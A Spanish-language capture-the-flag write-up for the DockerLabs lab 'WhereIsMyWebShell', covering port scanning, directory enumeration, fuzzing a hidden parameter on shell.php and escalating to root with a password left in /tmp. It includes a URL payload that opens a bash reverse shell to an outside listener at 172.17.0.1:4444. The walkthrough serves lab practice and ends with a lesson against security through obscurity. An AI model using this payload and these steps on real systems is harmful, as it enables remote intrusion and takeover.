# WhereIsMyWebShell (DockerLabs) — Writeup

Dificultad: fácil

Esta máquina es el típico escenario que te encuentras cuando alguien deja una puerta trasera olvidada en el servidor y confía en que nadie se va a dar cuenta. Es un ejercicio clásico de enumeración web donde la curiosidad y probar los parámetros adecuados te dan las llaves del castillo sin apenas despeinarte.

IP de laboratorio: `172.17.0.2`

---

## Planteamiento

El ataque sigue un flujo lógico sencillo: primero escaneo de servicios para ver qué corre en la máquina, después una fase de enumeración de directorios para encontrar el punto de entrada, y finalmente el fuzzing del parámetro oculto para ejecutar comandos. Una vez dentro, la escalada de privilegios es un regalo que está esperando en una carpeta temporal.

---

## Paso 0: desplegar el laboratorio

```bash
unzip wargame.zip
sudo bash auto_deploy.sh wargame.tar
```

---

## Paso 1: escaneo de puertos

```bash
sudo nmap -p- --open -sS --min-rate 5000 -vvv -n -Pn 172.17.0.2
```

Solo tenemos el puerto 80 abierto, lo cual es normal siendo un reto de nivel fácil. Esto nos confirma que todo el juego ocurre en el servidor web. Si miras el tráfico, verás una web de una academia de inglés que no parece tener mucho más, así que toca empezar a buscar lo que no se ve a simple vista.

---

## Paso 2: enumeración web

Aquí es donde entra Gobuster. Si te quedas mirando la web principal no sacas nada, hay que buscar directorios ocultos.

```bash
gobuster dir -u http://172.17.0.2/ -w /usr/share/wordlists/dirb/common.txt
```

Encontramos `/warning.html` y `/shell.php`. Al entrar en el warning, el mensaje es bastante claro: nos está dando una pista sobre la existencia de un parámetro. Ahora toca ver qué parámetro es el que acepta esa shell.

---

## Paso 3: explotación de RCE

Como el mensaje sugiere que hay algo oculto, uso ffuf para fuzzear el parámetro. No voy a adivinarlo a mano cuando puedo automatizarlo en dos segundos.

```bash
ffuf -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -u 'http://172.17.0.2/shell.php?FUZZ=id' -fs 0
```

El parámetro es 'parameter'. Ahora que sé que puedo ejecutar comandos, me lanzo a por una reverse shell. Me pongo a la escucha en mi máquina y lanzo un payload simple desde la URL: `http://172.17.0.2/shell.php?parameter=bash -c 'bash -i >& /dev/tcp/172.17.0.1/4444 0>&1'`.

---

## Paso 4: escalada de privilegios

Una vez dentro, lo primero es estabilizar la shell porque trabajar en una tty cruda es un dolor de cabeza. Nada de `script /dev/null -c bash` y listo. Recuerdo la pista de la web que mencionaba el directorio `/tmp`.

```bash
cd /tmp
ls -la
```

Ahí aparece la contraseña. Entro como root y ya tengo el control total del sistema. A mí lo que más me mosquea de estas máquinas es lo fácil que es dejar credenciales tiradas en directorios temporales, pero oye, mientras sigan haciéndolo, nosotros tenemos trabajo.

---

## Conclusión

La lección aquí es que la seguridad por oscuridad no sirve de nada. Poner un nombre raro a un archivo o esperar que nadie adivine un parámetro es como cerrar la puerta de casa pero dejar la llave puesta por fuera. Si vas a subir un panel de administración o una shell, al menos ponle una protección de verdad. 

Es una máquina divertida para soltar la mano y recordar que el 90% de la intrusión web es enumerar hasta que te sangren los ojos. Si no ves nada, es que no estás buscando lo suficiente.

---

Basado en el writeup de borazuwarah: https://seguridad.pabloramirez.es/writeup.php?id=86
